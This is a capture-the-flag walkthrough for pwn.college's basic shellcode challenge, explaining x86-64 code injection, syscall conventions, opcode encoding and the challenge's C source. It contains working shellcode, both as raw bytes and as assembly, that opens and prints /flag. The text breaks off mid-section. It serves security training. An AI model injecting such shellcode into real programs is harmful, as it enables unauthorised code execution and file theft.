# Stage 15: Basic Shellcode — CTF Walkthrough

## Module Metadata

| Field | Value |
|-------|-------|
| **Module Name** | Pwn.College — Binary Exploitation |
| **Level** | — |
| **Estimated Time** | — |
| **Category** | Binary Exploitation / Reversing |
| **Platform** | Linux x86-64 |
| **Binary** | `binary-exploitation-basic-shellcode` |
| **VT Score** | N/A |

---

## Challenge

`/challenge/binary-exploitation-basic-shellcode`. Raw x86-64 shellcode is written to the binary's stdin: it opens `/flag`, reads its contents, and writes them back to stdout. The shellcode is emitted verbatim through a heredoc.

## Solution

```bash
python3 << 'EOF' | /challenge/binary-exploitation-basic-shellcode
import sys

shellcode = b"\x48\x31\xf6\x56\x48\xbf\x2f\x66\x6c\x61\x67\x00\x00\x00\x57\x54\x5f\x6a\x02\x58\x99\x0f\x05\x48\x89\xc7\x48\x89\xe6\x48\x31\xd2\x66\xba\x00\x01\x48\x31\xc0\x0f\x05\x48\x89\xc2\x48\x31\xc0\x48\xff\xc0\x48\x31\xff\x48\xff\xc7\x0f\x05"

sys.stdout.buffer.write(shellcode)
EOF
```

---

## From Raw Bytes to Executable Instructions: A Deep Dive into pwn.college Basic Shellcode


**Category:** Binary Exploitation | Exploit Development | Linux Internals | Assembly | Shellcode Research  
**Platform:** pwn.college  
**Challenge:** `binary-exploitation-basic-shellcode`  
**Architecture:** x86-64  
**Operating System:** Linux  
**Primary Language:** NASM Assembly / C

---

### Abstract

This research documents an investigation of the Basic Shellcode challenge on pwn.college, focusing on how attacker-controlled machine code can be placed into stack memory and executed directly by a program.

The investigation covers the complete workflow, beginning with initial terminal reconnaissance and source-code inspection, followed by shellcode construction, assembly, machine-code analysis, and execution verification.

Particular attention is given to understanding randomized stack addresses, position-independent code, Linux x86-64 system-call conventions, instruction encoding, and the relationship between source code and actual processor execution.

The practical investigation successfully demonstrated execution of a minimal shellcode payload using the Linux `exit` system call. A separate flag-reading payload was subsequently designed as the next stage, but its execution and flag retrieval remain unverified in the available terminal evidence.

The central objective is to understand how exploit developers move from raw input bytes to executable instructions and how they verify each stage independently.

---

### Table of Contents

1. Challenge Overview
2. Initial Environment Reconnaissance
3. First Execution and Failure Analysis
4. Understanding the Initial Memory Address
5. Permission Error and Working Directory Resolution
6. Writing the First Assembly Payload
7. Assembling Raw Machine Code
8. Hexadecimal and Opcode Analysis
9. Executing Shellcode
10. Understanding Linux System Calls
11. Reverse Engineering the C Source Code
12. Understanding Addresses in Exploit Development
13. Position-Independent Shellcode
14. Designing the Flag-Reading Payload
15. Complete Reproduction Guide
16. Further Debugging and Exploit-Development Tools
17. Mistakes and Technical Lessons
18. Advanced Investigation Opportunities
19. Final Findings

---

### 1. Challenge Overview

The challenge description provided the following objective:

```text
Write and execute shellcode to read the flag!
```

The program introduces the following execution scenario:

```text
This challenge reads in some bytes, modifies them (depending on the specific challenge configuration), and executes them
as code! This is a common exploitation scenario, called `code injection`.
```

This is an exercise in **code injection**.

Code injection occurs when data supplied to a program is interpreted and executed as instructions rather than being treated exclusively as ordinary input.

In this challenge, the program intentionally provides an environment where shellcode can be supplied through standard input and executed from stack memory.

### 1.1 What is shellcode?

Shellcode is a sequence of machine-code instructions designed to perform a particular operation when executed.

Unlike a normal application, shellcode does not necessarily need:

- A conventional executable file.
- A separate ELF entry point.
- A C runtime.
- A normal application startup sequence.
- External libraries.

It can consist of raw CPU instructions loaded into an executable memory region.

For this challenge, the architecture is x86-64, so the supplied bytes must represent valid x86-64 instructions.

### 1.2 What happens internally?

The execution flow is:

```text
            User supplies bytes
                    |
                    v
             Standard input
                    |
                    v
              read() syscall
                    |
                    v
           Stack-based buffer
                    |
                    v
             Capstone decoder
                    |
                    v
           Shellcode disassembly
                    |
                    v
          Indirect function call
                    |
                    v
             CPU execution
                    |
                    v
           Linux system calls
```

The interesting part is the final transition:

The program takes a memory location containing user-supplied bytes and transfers processor execution to that location.

This is the fundamental concept being demonstrated.

### 1.3 Why is this not a conventional buffer overflow?

A traditional stack buffer overflow generally involves writing beyond a buffer boundary and potentially corrupting adjacent stack data, including a saved return address.

That is not what we demonstrated here.

The program deliberately reads up to `0x1000` bytes into a `0x1000`-byte buffer and then executes the contents.

The challenge is about shellcode construction and execution, not overwriting a return address.

---

### 2. Initial Environment Reconnaissance

Our first recorded terminal command was:

```bash
acd /challenge/
```

The terminal returned:

```text
bash: acd: command not found
```

### 2.1 Why did it fail?

`acd` is not a standard Bash command.

The intended command was:

```bash
cd /challenge/
```

This successfully changed the working directory.

We then inspected the directory:

```bash
ls
```

Actual output:

```text
DESCRIPTION.md
binary-exploitation-basic-shellcode
binary-exploitation-basic-shellcode.c
```

### 2.2 Understanding the challenge files

| File | Purpose |
|---|---|
| `DESCRIPTION.md` | Contains the challenge objective |
| `binary-exploitation-basic-shellcode` | Executable challenge binary |
| `binary-exploitation-basic-shellcode.c` | Challenge source code |

A good reverse-engineering workflow starts by identifying the files available before attempting exploitation.

The source code can reveal how the program handles input, allocates memory, and transfers execution.

The binary can reveal the compiled implementation and runtime behavior.

The description establishes the intended objective.

**Research observation:** We had both the executable and its source code, allowing us to compare the intended implementation with actual execution.

---

### 3. First Execution and Failure Analysis

We executed:

```bash
./binary-exploitation-basic-shellcode
```

The program displayed:

```text
###
### Welcome to ./binary-exploitation-basic-shellcode!
###

This challenge reads in some bytes, modifies them (depending on the specific challenge configuration), and executes them
as code! This is a common exploitation scenario, called `code injection`. Through this series of challenges, you will
practice your shellcode writing skills under various constraints! To ensure that you are shellcoding, rather than doing
other tricks, this will sanitize all environment variables and arguments and close all file descriptors > 2.

In this challenge, shellcode will be copied onto the stack and executed. Since the stack location is randomized on every
execution, your shellcode will need to be *position-independent*.

Allocated 0x1000 bytes for shellcode on the stack at 0x7ffce4b488f0!
Reading 0x1000 bytes from stdin.
```

The program then waited for input.

We initially entered repeated ASCII characters:

```text
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
```

The resulting output included:

```text
This challenge is about to execute the following shellcode:

ERROR: Failed to disassemble shellcode! Bytes are:

      Address      |                      Bytes
--------------------------------------------------------------------
0x00007ffce4b488f0 | 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61
0x00007ffce4b48900 | 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61
0x00007ffce4b48910 | 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61 61
0x00007ffce4b48920 | 61 61 61 61 61 61 61 61 61 61 61 0a 04 00 00 00

Executing shellcode!

Illegal instruction
```

This was our first important observation.

#### 3.1 Understanding hexadecimal `0x61`

The character `a` has ASCII hexadecimal value:

```text
0x61
```

Therefore, repeated `a` characters produced repeated machine-code bytes:

```text
61 61 61 61 61 61 61 61
```

However, ASCII characters are not automatically valid machine instructions.

The processor interprets bytes according to the instruction set architecture and execution mode.

### Important x86-64 correction

Opcode `0x61` corresponds to `POPA/POPAD` in older 16-bit and 32-bit x86 execution modes.

It is invalid in 64-bit long mode and causes an invalid-opcode exception.

It is therefore not correct to interpret `0x61` as `pop rcx`. The single-byte `pop rcx` instruction uses opcode `0x59`.

This explains our failure.

### 3.2 Why did Capstone fail?

The program uses Capstone to disassemble shellcode before executing it.

Capstone was initialized for:

```c
#define CAPSTONE_ARCH CS_ARCH_X86
#define CAPSTONE_MODE CS_MODE_64
```

It therefore attempts to interpret the supplied bytes as x86-64 instructions.

Because the first byte was `0x61`, Capstone could not produce a valid instruction at the beginning of the buffer.

The program consequently displayed:

```text
ERROR: Failed to disassemble shellcode!
```

### 3.3 Why did the CPU report Illegal instruction?

After disassembly, the program still attempted execution:

```text
Executing shellcode!
```

The processor encountered an invalid instruction in 64-bit mode.

Linux delivered `SIGILL` to the process, and the shell displayed:

```text
Illegal instruction
```

There are two separate observations here:

| Component | Result |
|---|---|
| Capstone | Failed to decode the submitted bytes |
| CPU | Encountered an invalid instruction |
| Operating system | Terminated the process because of SIGILL |

A disassembler error and a processor execution failure are related in this instance, but they are not the same event.

**Exploit-development lesson:** Before executing shellcode, inspect its actual hexadecimal representation and verify that the bytes represent valid instructions for the intended architecture.

---

### 4. Understanding the Initial Memory Address

The challenge printed:

<mark>0x7ffce4b488f0</mark>

This address is particularly important.

It represents the beginning of the stack-based shellcode buffer.

The source code later confirmed that the program obtains this address from a local stack array.

### 4.1 Why should an exploit developer care?

When investigating shellcode execution, we need to identify:

1. Where the shellcode is stored.
2. How large the memory region is.
3. Whether that region is executable.
4. Which address execution begins at.
5. Whether the address remains constant between executions.

The buffer address tells us where the program placed the submitted instructions.

### 4.2 Memory layout

The first execution reported:

```text
Shellcode address: 0x7ffce4b488f0
Buffer size:       0x1000
```

The allocation size is:

```text
0x1000 = 4096 bytes
```

Illustrative memory layout:

```text
Higher memory addresses
        |
        v

+-----------------------------------+
|          Stack memory             |
|                                   |
|  Shellcode buffer                 |
|  Base: 0x7ffce4b488f0             |
|                                   |
|  Offset 0x00                      |
|  Offset 0x10                      |
|  Offset 0x20                      |
|  Offset 0x30                      |
|                                   |
|  Remaining allocated space        |
|                                   |
+-----------------------------------+

        ^
        |
Lower memory addresses
```

The diagram explains the buffer organization, not the complete process stack layout.

### 4.3 Why does the address change?

The challenge explicitly states that the stack location is randomized.

This is associated with Address Space Layout Randomization (ASLR).

ASLR changes memory locations between executions to make predictable memory references more difficult.

This is why the challenge requires position-independent shellcode.

A shellcode payload should not depend on a permanently fixed stack address.

---

### 5. Permission Error and Working Directory Resolution

We initially attempted to create an assembly file inside `/challenge`:

```bash
cat > exit.asm <<'EOF'
BITS 64
mov rax, 60
mov rdi, 0
syscall
EOF
```

The terminal returned:

```text
bash: exit.asm: Permission denied
```

### 5.1 Why did this happen?

The challenge directory was protected against writing.

We could execute the binary and inspect files, but the directory was not writable for our current user.

This is a normal situation in controlled security challenges.

Instead of attempting to modify challenge files, we moved into the home directory:

```bash
cd ~
```

The prompt changed to:

```text
hacker@binary-exploitation~basic-shellcode:~$
```

We then created our assembly file successfully.

**Practical lesson:** Keep generated assembly files, raw shellcode binaries, scripts, and debugging artifacts in a writable working directory.

---

### 6. Writing the First Assembly Payload

The objective at this stage was not yet flag retrieval.

First, we needed to prove that valid machine code could be assembled, loaded, decoded, and executed.

We created:

```bash
cat > exit.asm <<'EOF'
BITS 64
mov rax, 60
mov rdi, 0
syscall
EOF
```

### 6.1 Assembly source

```asm
BITS 64

mov rax, 60
mov rdi, 0

syscall
```

This is a minimal Linux x86-64 shellcode payload.

It invokes the Linux `exit` system call.

#### 6.2 Instruction-by-instruction explanation

### Instruction 1

```asm
BITS 64
```

This is an assembler directive.

It tells NASM to assemble the code using 64-bit instruction mode.

It does not produce a CPU instruction by itself.

This is important because x86-64 has instructions and encoding rules that differ from older x86 execution modes.

### Instruction 2

```asm
mov rax, 60
```

This places the value 60 into the RAX register.

On Linux x86-64, RAX is used to identify the system call.

The relevant syscall number is:

```text
60 = exit
```

Therefore, the program prepares the `exit` system call.

The assembler selected a 32-bit immediate encoding:

```asm
mov eax, 0x3c
```

Writing to EAX also clears the upper 32 bits of RAX.

Consequently, the result is equivalent to setting RAX to 60.

### Instruction 3

```asm
mov rdi, 0
```

RDI contains the first system-call argument.

The `exit` system call expects an exit status as its first argument.

We set:

```text
RDI = 0
```

This means successful termination status.

The corresponding encoded instruction is:

```asm
mov edi, 0
```

Writing to EDI zero-extends the value into RDI.

### Instruction 4

```asm
syscall
```

This instruction invokes the Linux system-call interface.

The processor transitions into the kernel's system-call handling path.

Linux identifies the requested operation using RAX and reads its arguments from the appropriate registers.

The operation is effectively:

```c
exit(0);
```

In a single-threaded challenge process, this terminates execution.

---

### 7. Assembling Raw Machine Code

We generated the machine-code binary using:

```bash
nasm -f bin exit.asm -o exit.bin
```

### 7.1 Understanding the NASM command

| Component | Meaning |
|---|---|
| `nasm` | Netwide Assembler |
| `-f bin` | Generate raw binary output |
| `exit.asm` | Input assembly file |
| `-o exit.bin` | Output filename |

The `bin` output format is especially useful when developing shellcode.

It generates raw instruction bytes rather than a standard ELF executable containing an ELF header and other executable metadata.

### 7.2 Inspecting the binary

We used:

```bash
xxd -g 1 exit.bin
```

Actual output:

```text
00000000: b8 3c 00 00 00 bf 00 00 00 00 0f 05  .<..........
```

This is one of the most important observations from the session.

We had successfully translated assembly instructions into raw machine code.

---

### 8. Hexadecimal and Opcode Analysis

Our generated bytes were:

```text
b8 3c 00 00 00 bf 00 00 00 00 0f 05
```

Total length:

```text
12 bytes
```

Let's examine each instruction.

| Offset | Bytes | Instruction |
|---|---|---|
| `0x00` | `b8 3c 00 00 00` | `mov eax, 0x3c` |
| `0x05` | `bf 00 00 00 00` | `mov edi, 0` |
| `0x0a` | `0f 05` | `syscall` |

### 8.1 First instruction

```text
b8 3c 00 00 00
```

The opcode `B8` encodes a move into EAX using an immediate 32-bit value.

The remaining four bytes represent:

```text
3c 00 00 00
```

In little-endian representation:

```text
0x0000003c
```

Decimal:

```text
60
```

### 8.2 Second instruction

```text
bf 00 00 00 00
```

Opcode `BF` encodes a move into EDI using a 32-bit immediate value.

The immediate is zero.

Therefore:

```text
EDI = 0
```

### 8.3 Third instruction

```text
0f 05
```

These bytes encode:

```asm
syscall
```

This invokes the Linux system-call interface.

### 8.4 Why is little-endian important?

x86-64 uses little-endian representation for multi-byte values.

The least significant byte is stored first.

For example:

```text
Value:       0x12345678
Memory:      78 56 34 12
```

This is important when analyzing:

- Machine-code immediates.
- Stack values.
- Addresses.
- Pointers.
- Packed structures.
- Binary file contents.

Understanding byte order is essential during reverse engineering and exploit development.

---

### 9. Executing Shellcode

After generating the raw binary, we executed:

```bash
/challenge/binary-exploitation-basic-shellcode < exit.bin
```

The redirection operator:

```bash
< exit.bin
```

connects the file to the program's standard input.

The challenge reads the machine-code bytes directly from that input.

The actual output included:

```text
###
### Welcome to /challenge/binary-exploitation-basic-shellcode!
###

This challenge reads in some bytes, modifies them (depending on the specific challenge configuration), and executes them
as code! This is a common exploitation scenario, called `code injection`. Through this series of challenges, you will
practice your shellcode writing skills under various constraints! To ensure that you are shellcoding, rather than doing
other tricks, this will sanitize all environment variables and arguments and close all file descriptors > 2.

In this challenge, shellcode will be copied onto the stack and executed. Since the stack location is randomized on every
execution, your shellcode will need to be *position-independent*.

Allocated 0x1000 bytes for shellcode on the stack at 0x7ffd3dbb1af0!
Reading 0x1000 bytes from stdin.
```

Notice the changed shellcode address:

<mark>0x7ffd3dbb1af0</mark>

This differs from the earlier observation:

```text
0x7ffce4b488f0
```

The disassembly was successful:

```text
This challenge is about to execute the following shellcode:

      Address      |                      Bytes                    |          Instructions
------------------------------------------------------------------------------------------
0x00007ffd3dbb1af0 | b8 3c 00 00 00                                | mov eax, 0x3c
0x00007ffd3dbb1af5 | bf 00 00 00 00                                | mov edi, 0
0x00007ffd3dbb1afa | 0f 05                                         | syscall

Executing shellcode!
```

This proves that the challenge recognized the raw bytes as three valid x86-64 instructions.

#### 9.1 Important instruction addresses

The successful shellcode began at:

```text
0x7ffd3dbb1af0
```

The instructions appeared at:

| Address | Offset from shellcode base | Instruction |
|---|---:|---|
| `0x7ffd3dbb1af0` | `0x00` | `mov eax, 0x3c` |
| `0x7ffd3dbb1af5` | `0x05` | `mov edi, 0` |
| `0x7ffd3dbb1afa` | `0x0a` | `syscall` |

The first instruction is five bytes long.

The second instruction is also five bytes long.

The syscall instruction is two bytes long.

Therefore:

```text
5 + 5 + 2 = 12 bytes
```

This matches the size of our generated raw binary.

#### 9.2 Why did execution succeed?

The challenge copied the bytes into stack memory.

Capstone successfully decoded the instructions.

The program then transferred execution to the shellcode buffer.

The CPU executed:

```asm
mov eax, 60
mov edi, 0
syscall
```

The Linux kernel processed the exit request.

The process terminated without returning to the challenge's normal C execution flow.

This is why the following normal program output was not reached:

```c
printf("### Goodbye!\n");
```

The system call does not return to the following instruction.

#### 9.3 Verify the process exit status

We executed:

```bash
echo $?
```

Actual output:

```text
0
```

In Bash, `$?` contains the exit status of the most recently completed foreground command.

An exit status of zero means successful termination.

In this case, it is consistent with our shellcode invoking:

```c
exit(0);
```

Important distinction:

**This confirms execution of the exit shellcode. It does not confirm that the challenge flag was retrieved.**

---

### 10. Understanding Linux System Calls

The shellcode used the Linux x86-64 syscall convention.

The main registers are:

| Register | Purpose |
|---|---|
| RAX | System-call number and return value |
| RDI | First argument |
| RSI | Second argument |
| RDX | Third argument |
| R10 | Fourth argument |
| R8 | Fifth argument |
| R9 | Sixth argument |

For the initial payload:

```asm
mov eax, 60
mov edi, 0
syscall
```

The register state immediately before the syscall is:

| Register | Value | Meaning |
|---|---:|---|
| RAX | 60 | `exit` syscall |
| RDI | 0 | Exit status |

The system-call instruction transfers control to kernel handling.

On x86-64, `SYSCALL` also affects processor state, including saving the next user-mode instruction address in RCX and saving flags in R11.

These registers are therefore treated as clobbered by the syscall instruction.

### Important distinction: function calls versus syscalls

A normal Linux x86-64 System V function call convention uses RDI, RSI, RDX, RCX, R8, and R9 for its first six integer or pointer arguments.

The Linux syscall convention differs at the fourth argument:

```text
Function call: RCX
System call:   R10
```

This distinction matters when translating ordinary function behavior into direct shellcode system calls.

---

### 11. Reverse Engineering the Challenge Source Code

We inspected the provided C source:

```bash
cat /challenge/binary-exploitation-basic-shellcode.c
```

The source included:

```c
#define _GNU_SOURCE 1

#include <stdlib.h>
#include <stdint.h>
#include <stdbool.h>
#include <stdio.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <time.h>
#include <errno.h>
#include <assert.h>
#include <libgen.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <sys/signal.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/sendfile.h>
#include <sys/prctl.h>
#include <sys/personality.h>
#include <arpa/inet.h>

#include <capstone/capstone.h>
```

The source uses standard Linux headers and the Capstone disassembly library.

We will focus on the important functions and instructions rather than treating every header as an independent exploitation primitive.

#### 11.1 Capstone architecture configuration

The source defines:

```c
#define CAPSTONE_ARCH CS_ARCH_X86
#define CAPSTONE_MODE CS_MODE_64
```

These definitions instruct Capstone to decode x86 instructions in 64-bit mode.

This matters because identical byte sequences can have different meanings across x86 execution modes.

A byte that represents a valid 32-bit instruction may be invalid in x86-64.

#### 11.2 Disassembly function

The challenge defines:

```c
void print_disassembly(void *shellcode_addr, size_t shellcode_size)
{
    csh handle;
    cs_insn *insn;
    size_t count;
```

Parameters:

| Parameter | Purpose |
|---|---|
| `shellcode_addr` | Starting address of the shellcode |
| `shellcode_size` | Number of bytes read from input |

The next operation initializes Capstone:

```c
if (cs_open(CAPSTONE_ARCH, CAPSTONE_MODE, &handle) != CS_ERR_OK)
```

`cs_open()` creates a disassembler instance.

The source then decodes the shellcode:

```c
count = cs_disasm(handle, shellcode_addr, shellcode_size,
                  (uint64_t)shellcode_addr, 0, &insn);
```

Important arguments:

- The architecture-specific byte stream.
- The number of bytes available.
- The runtime address used as the disassembly address.
- The requested instruction count.
- The output instruction structure.

If decoding succeeds, Capstone returns instruction information.

If no instructions can be decoded, the source prints the error report.

This explains our first failed disassembly.

#### 11.3 Instruction display

The source prints:

```c
printf("0x%016lx | ", (unsigned long)insn[j].address);
```

This displays the instruction's runtime address.

It then prints the raw bytes:

```c
for (int k = 0; k < insn[j].size; k++)
    printf("%02hhx ", insn[j].bytes[k]);
```

Finally, it prints:

```c
printf(" | %s %s\n", insn[j].mnemonic, insn[j].op_str);
```

This gives us three important pieces of information:

1. Instruction address.
2. Encoded machine-code bytes.
3. Human-readable instruction.

This format is useful because it directly connects assembly interpretation to the original machine code.

#### 11.4 Global shellcode variables

The source defines:

```c
void *shellcode;
size_t shellcode_size;
```

The pointer identifies the shellcode buffer.

The size variable records how many bytes were actually read.

#### 11.5 Main function

The program begins with:

```c
int main(int argc, char **argv, char **envp)
```

This is the normal C program entry function.

The source then disables buffering on standard input and output:

```c
setvbuf(stdin, NULL, _IONBF, 0);
setvbuf(stdout, NULL, _IONBF, 0);
```

This helps ensure that prompts and output are delivered immediately.

### Closing file descriptors

```c
for (int i = 3; i < 10000; i++)
    close(i);
```

This closes file descriptors 3 through 9999.

The intention is to leave standard input, standard output, and standard error available while removing inherited additional file descriptors.

The challenge's introductory text describes this as closing file descriptors greater than 2.

Strictly speaking, the source loop covers a finite range rather than every mathematically possible descriptor value.

### Sanitizing arguments

```c
for (char **a = argv; *a != NULL; a++)
    memset(*a, 0, strlen(*a));
```

This overwrites the contents of the argument strings.

### Sanitizing environment variables

```c
for (char **a = envp; *a != NULL; a++)
    memset(*a, 0, strlen(*a));
```

This similarly overwrites the contents of environment-variable strings.

This removes common opportunities to rely on attacker-controlled environment strings as convenient payload storage.

The strings' terminating null bytes are not overwritten by these calls.

#### 11.6 Stack buffer allocation

One of the most important lines is:

```c
uint8_t shellcode_buffer[0x1000];
```

This declares a local stack array.

Its size is:

```text
0x1000 = 4096 bytes
```

Next:

```c
shellcode = (void *)&shellcode_buffer;
```

This stores the address of that array in the global shellcode pointer.

For this use, the numerical address is the beginning of the buffer.

The program then prints:

```c
printf("Allocated 0x1000 bytes for shellcode on the stack at %p!\n",
       shellcode);
```

That is where our observed addresses originated.

#### 11.7 Reading shellcode

The next important line is:

```c
shellcode_size = read(0, shellcode, 0x1000);
```

Let's break it down.

| Argument | Meaning |
|---|---|
| `0` | Standard input file descriptor |
| `shellcode` | Destination buffer |
| `0x1000` | Maximum requested number of bytes |

The system call reads bytes into the stack buffer.

An important detail: `read()` does not promise to fill the entire requested buffer.

For our file-redirection test, the generated file contained only 12 bytes.

Therefore, the program received 12 bytes rather than 4096.

The return value represents the actual number of bytes read.

This value was stored in `shellcode_size`.

The source then checks:

```c
assert(shellcode_size > 0);
```

If no bytes were supplied, the assertion would fail.

#### 11.8 Disassembly and execution

The source executes:

```c
print_disassembly(shellcode, shellcode_size);
```

This is the analysis stage.

Then:

```c
((void(*)())shellcode)();
```

This is the actual execution stage.

It casts the shellcode address to a function-pointer type and invokes it.

Conceptually:

```c
// Transfer execution to the memory containing shellcode.
execute_shellcode_at(shellcode);
```

The actual expression is a C function-pointer cast and call, not a real named function.

The program assumes that the memory containing the shellcode is executable.

### Executable stack implications

A processor cannot normally execute instructions from a memory page marked non-executable.

Therefore, the successful shellcode execution establishes that the challenge's runtime configuration permitted instruction execution from this buffer.

To inspect the underlying ELF stack permission metadata independently, use:

```bash
readelf -W -l /challenge/binary-exploitation-basic-shellcode | grep GNU_STACK
```

This command was not executed during our recorded session.

It is a recommended verification step.

---

### 12. Understanding Addresses in Exploit Development

This is one of the most important sections of the investigation.

Exploit development frequently depends on identifying the right memory location and understanding its relationship to the CPU's execution state.

Not every address is equally important in every challenge.

For this particular exercise, the shellcode buffer address is the first relevant address to understand.

#### 12.1 Addresses actually observed

| Observation | Address | Meaning |
|---|---|---|
| First execution | `0x7ffce4b488f0` | Stack-based shellcode buffer |
| Second execution | `0x7ffd3dbb1af0` | Stack-based shellcode buffer |
| First instruction | `0x7ffd3dbb1af0` | Beginning of the executed shellcode |
| Second instruction | `0x7ffd3dbb1af5` | Five bytes after the shellcode base |
| Third instruction | `0x7ffd3dbb1afa` | Ten bytes after the shellcode base |

These values were observed directly in the challenge output.

They are runtime addresses, not permanent addresses.

#### 12.2 Which addresses should an exploit developer inspect first?

The answer depends on the vulnerability and exploitation primitive.

For a stack-based shellcode challenge, the investigation should begin with the shellcode buffer and the instructions that access it.

For other exploitation scenarios, the most useful address might instead be a return address, function pointer, heap object, GOT entry, or shared-library mapping.

The following categories are important.

| Address category | What it represents | Why it matters | Observed here? |
|---|---|---|---|
| Shellcode buffer | Location containing supplied instructions | Identifies execution target | Yes |
| Stack pointer (RSP) | Current stack position | Important for stack-relative memory | No |
| Frame pointer (RBP) | Frame reference when used | Helps understand stack layout | No |
| Instruction pointer (RIP) | Current instruction location | Identifies actual CPU execution position | Not directly inspected |
| Return address | Location for returning from a call | Important in control-flow hijacking | No |
| ELF base | Base address of executable mapping | Needed when interpreting PIE-relative offsets | No |
| PIE base | Randomized executable image base | Relevant to address calculations | No |
| libc base | Beginning of libc mapping | Relevant to libc function addresses | No |
| GOT address | Global Offset Table location | Useful for dynamic symbol resolution analysis | No |
| PLT address | Procedure Linkage Table entry | Useful for imported function calls | No |
| Heap address | Dynamically allocated memory | Relevant to heap corruption | No |

Unknown does not mean irrelevant in every exploit.

It means we did not collect that information during this particular investigation.

#### 12.3 Stack pointer: RSP

RSP identifies the current top of the stack.

An exploit developer uses RSP to understand:

- Where current stack allocations begin.
- Where local data is located.
- How stack-relative addressing works.
- How function calls affect the stack.
- Whether shellcode is using stack memory for data.

We did not inspect RSP using a debugger.

Recommended command:

```gdb
info registers rsp
```

Memory inspection:

```gdb
x/32gx $rsp
```

#### 12.4 Frame pointer: RBP

RBP is commonly used as a frame pointer in traditional x86-64 function prologues.

It may help identify:

- Saved frame pointers.
- Local variable locations.
- Stack-frame boundaries.
- Saved return addresses.

However, modern compilers can omit frame pointers.

RBP is not guaranteed to function as a frame pointer in every compiled binary.

Recommended command:

```gdb
info registers rbp
```

#### 12.5 Instruction pointer: RIP

RIP identifies the current instruction location.

This register is extremely important during debugging.

When shellcode begins execution, the intended starting instruction is located at the printed shellcode-buffer address.

For our successful payload, that starting address was:

```text
0x7ffd3dbb1af0
```

However, the terminal did not directly display a captured RIP register value.

To verify the register state, use:

```gdb
info registers rip
```

#### 12.6 Return address

A return address is a control-flow destination stored by a call operation.

In common x86-64 calling sequences, a `call` instruction pushes the address of the following instruction onto the stack.

A corresponding `ret` consumes that address and transfers control there.

Return addresses become especially important when analyzing stack-based memory corruption and control-flow hijacking.

We did not overwrite or inspect any return address in this challenge.

#### 12.7 PIE base address

Position-independent executables can be loaded at different runtime addresses.

Their function and instruction locations can be expressed as:

```text
Runtime address = Module base + Relative offset
```

For this challenge, we did not collect the ELF base or establish whether the binary uses PIE.

Recommended commands:

```bash
file /challenge/binary-exploitation-basic-shellcode
```

```bash
readelf -h /challenge/binary-exploitation-basic-shellcode
```

```bash
readelf -W -l /challenge/binary-exploitation-basic-shellcode
```

#### 12.8 libc base address

libc is the standard C library on many Linux systems.

When analyzing more advanced binary exploitation scenarios, researchers often investigate:

- libc mapping base.
- Imported functions.
- Resolved symbols.
- Dynamic linking.
- Runtime library offsets.

We did not require libc addresses for our direct syscall payload.

This is a useful distinction: shellcode can interact directly with the kernel without calling libc functions.

#### 12.9 GOT and PLT

The Global Offset Table and Procedure Linkage Table support dynamic symbol resolution.

They are particularly relevant when an ELF executable calls functions from shared libraries.

A researcher may inspect them with:

```bash
objdump -R /challenge/binary-exploitation-basic-shellcode
```

```bash
objdump -d -Mintel /challenge/binary-exploitation-basic-shellcode
```

Neither command was run during this session.

#### 12.10 Address Investigation Checklist

During future binary exploitation work, investigate these items in a logical order:

| Priority | Item | Why inspect it? |
|---:|---|---|
| 1 | Architecture | Determines valid instruction set |
| 2 | Input buffer | Establishes where attacker-controlled bytes reside |
| 3 | Buffer size | Helps understand data boundaries |
| 4 | Memory permissions | Determines whether memory can be executed or modified |
| 5 | Instruction pointer | Establishes where execution currently occurs |
| 6 | Stack pointer | Helps understand the current stack state |
| 7 | Relative offsets | Helps calculate positions within a memory region |
| 8 | Return addresses | Relevant to control-flow analysis |
| 9 | Module base addresses | Relevant to PIE and shared-library analysis |
| 10 | Security mitigations | Identifies constraints on exploitation |

For this challenge, priorities 1 through 5 provide the most immediate value.

---

### 13. Position-Independent Shellcode

The challenge explicitly requires position-independent shellcode.

This requirement follows from stack randomization.

#### 13.1 What is position-independent code?

Position-independent code is code that does not depend on being loaded at one predetermined absolute address.

Consider the following conceptual example:

```asm
jmp 0x7ffce4b488f0
```

This depends on a specific address.

If ASLR moves the relevant memory region, the reference can become invalid.

By contrast, relative addressing calculates locations based on the current instruction position.

This allows code to locate nearby instructions or data without knowing its absolute runtime address.

#### 13.2 Why did our first payload work?

Our exit shellcode contained:

```asm
mov eax, 60
mov edi, 0
syscall
```

It did not reference:

- A fixed stack address.
- A hardcoded executable address.
- A hardcoded library address.
- An absolute pointer to data.

Its behavior depends only on register values and a system call.

That is why it can execute at different stack locations.

#### 13.3 RIP-relative addressing

A useful instruction for position-independent data access is:

```asm
lea rdi, [rel filename]
```

The `rel` operand requests RIP-relative addressing.

Conceptually:

```text
Target address = Instruction-relative location + Encoded displacement
```

The assembler calculates the displacement between the instruction and the embedded label.

Because the relationship between the instruction and its label remains constant when the code is relocated together, this technique supports position-independent data access.

The next-stage proposed payload uses this approach.

---

### 14. Designing the Flag-Reading Payload

After verifying basic shellcode execution, the next objective is to read `/flag`.

The required sequence is:

```text
Open file
   |
   v
Read file contents
   |
   v
Write contents to stdout
   |
   v
Exit
```

This can be implemented using direct Linux system calls.

#### 14.1 Proposed assembly source

The following payload was designed during the conversation:

```asm
BITS 64
default rel

; Allocate 256 bytes on stack for flag contents
sub rsp, 0x100

; open("/flag", O_RDONLY, 0)
lea rdi, [rel filename]
xor esi, esi
xor edx, edx
mov eax, 2
syscall

; read(fd, rsp, 256)
mov edi, eax
mov rsi, rsp
mov edx, 0x100
xor eax, eax
syscall

; write(stdout, rsp, bytes_read)
mov edx, eax
mov edi, 1
mov rsi, rsp
mov eax, 1
syscall

; exit(0)
mov eax, 60
xor edi, edi
syscall

filename:
    db "/flag", 0
```

**Evidence status:** This is a proposed payload from the conversation. No NASM output, generated `readflag.bin`, runtime disassembly, or successful flag output was provided. It must not be treated as verified execution.

#### 14.2 Understanding the first operation: open

```asm
lea rdi, [rel filename]
xor esi, esi
xor edx, edx
mov eax, 2
syscall
```

The Linux x86-64 syscall number is:

```text
2 = open
```

The arguments are:

| Register | Value | Purpose |
|---|---|---|
| RDI | Address of `/flag` | Filename |
